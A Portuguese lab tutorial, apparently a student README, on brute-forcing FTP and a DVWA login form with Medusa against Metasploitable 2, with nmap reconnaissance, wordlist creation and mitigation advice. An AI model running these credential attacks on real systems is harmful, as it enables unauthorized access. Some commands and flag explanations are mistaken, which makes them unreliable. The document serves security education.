# DIO_Brute_Force

## O que e Brute Force?

Um ataque de força bruta éUm método de cibersegurança em que o atacante usam tentativa e erro para adivinhar credenciais de login, chaves de criptografia ou páginas web ocultas. Ao testar sistematicamente todas as combinações possíveis — frequentemente usando ferramentas automatizadas — eles visam, eventualmente, adivinhar corretamente e obter acesso não autorizado. É uma técnica simples, porém confiável e que exige alto poder computacional.

## O que e kali linux?

O Kali Linux é uma distribuição Linux baseada em Debian, projetada especificamente para segurança da informação, testes de penetração (pentest), pesquisa de segurança e perícia forense. Desenvolvido pela Offensive Security, ele é amplamente utilizado por profissionais de TI para identificar vulnerabilidades e auditar redes.

## O que e Medusa?

O medusa e uma ferramenta voltada a ataques de rede, tem uma otima velocidade e alta escalabilidade. Muito ultilizado para testes de multiplos usuarios ou senhas paralelas. Podendo usar parametros personalizados dependendo do protocolo, isso otimiza a precisao dos ataques em um servico complexo.

Antes de qualquer coisa, este conteudo e totalmente educativo, onde o intuito e de entender e compreender como funciona um ataque para ter uma base de como mitigar este tipo de acao.

Para iniciar os nosso precisamos ter baixado uma VM para um ambiente de teste , o kali linux que sera nosso sistema que vai fazer a invasao e o metasploitable 2 que serar o sistema que vai ser o alvo do ataque.

Depois de baixar e instalar em sua VM , abriremos o Kali e o Meta para poder-mos comecar nosso estudo.

Primeiro passo e pegar o ip da maquina alvo

```
ip a
```

1-Depois de ter o ip em maos, vamos para a etapa de reconhecimento, onde iremos pingar na rede para ver se esta rodando tudo certo

```
ping -c 3 (ip da maquina alvo)
```

2- Este comando vai responsavel por escanear as portas da maquina alvo

```
nmap -sV -p 21,22,80,445,139 (ip do alvo)
```
Esta funcao tem como objetivo ver qual a porta esta vulneravel e qual a vercao dela ex: porta 21 ftp apareceu como aberto isto indica que o ftp esta abilitado e esta rodando em uma versao antiga , por ser vulneravel.
E importante que as versoes seja bem guardado , pois se alguem descobre uma vulnerabilidade todas as outras maquinas que rodarem a mesma versao serao alvo do mesmo ataque.

3- Testar se realmente a porta que ele indicou esta ativa

```
ftp (ip da maquina alvo)
```
Se estiver ativa a porta ele vai aparecer que esta conectado e vai pedir o loguin e a senha da maquina user

### Agora iremos Criar duas lista de arquivo uma para o usuario e outra para a senha

1-Criar duas listas para que possamor prosseguir nos testes.

Lista de User
```
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt 
```

lista de password
```
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt 
```
Estes arquivos estarao no Home , entrando la voce consegue abrir o bloco de texto e colocar a sua lista de nomes e senhas

Agora vamos Comecar o ataque com o Medusa

1-

```
medusa -h (ip do alvo) -U users.txt -P oass.txt -M ftp -t 6
```

-h = E o modulo do ip

-U = E o modulo da lista de user

-P = E o modulo da senha 

-M = Modulo responsavel especifico para ataques SMB

-t = Therds simultaneas 

Quando o Medusa terminar , ele vai nos dizer se encontrou um conjuntos de senhas validas ou nao, se encontrou ele vai aparecer SUCCESS, com isto nos conseguire-mos acessar o ftp com essas credenciais

Em seguida iremos validar se a credencia que ele me retornou realmente e valida ou nao.

```
ftp (ip da maquina alvo)
```

```
Loguin: (a que ele me retornou pelo medusa)

Senha: ( a que ele me retornou pelo medusa)
```
Se der tudo certo ele vai dar Loguin "seccessful"

Com isto consegui-mos estabelecer uma conexao bem-sucedida , e com isto eu ja estou no prompt do ftp.


### Brute force em formularios

O processo inicial e parcialmente parecido com o primeiro, iremos ter que criar uma lista de user e password onde iremos importa nossa lista para que o meduas possa ultilizar no nosso ataque.


Lista de User
```
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt 
```

lista de password
```
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt 
```

```
medusa -h (ip do alvo) -U users.txt -P pass.txt -http\
-m PAGE: '/dvwa/loguin.php'\
-m FORM: 'username= ....'\
-m 'FAIL=Login failed' -t 6

```

Com isto conseguimos ter acesso ao formulario de forma simple, este e so um ambiente de testes, existe sim formularios que tenha sistemas de mitigacao como por exemplo token csrf (é um valor único, secreto e imprevisível gerado por aplicações do lado do servidor para prevenir ataques maliciosos.), isto garante um nivel a mais de protecao existe algumas bibliotecas que ja importao obrigatoriamente os mecanismos de seguranca para o seu formulario, garantindo que nao seja vulneravel  a csrf.

Colocar um Cookies obrigatoris, o loguin so vai funcionar com o  Cookies obrigatorios.

E o captcha ele vai exigir a verificacao humana.

#### Conclusao

Vemos o quao simples e um ataque de brute force em servidores que nao tenha seu sistema atualizado. Isto facilita e muito para o atacante que precisa de informacoes precisas para conseguir fazer um ataque bem sucedido, Muitos funcionarios de empressas costumao usar senhas padroes e isto facilita muito a vida de quem ataca, pois existe Wordlist ja com milahres de senhas padroes que a maioria dos user usao em seus respectivos acessos, Depois que o atacante esta dentro ele tem acessos parcial a todos os documentos que a vitima possa ter acesso. 
As empressas precisao colocar multiplos fatores para mitigar este tipo de ataques " isto nao vai garantir que o sistema esta impenetravel" mas vai trazer um nivel de seguranca maior para os seus dados. Outro ponto e a consientizacao de seus funcionarios da importancia de por senhas mais complexas e em certo periodo de tempo esta trocando-a para que aja uma maior protecao de seus servidores.

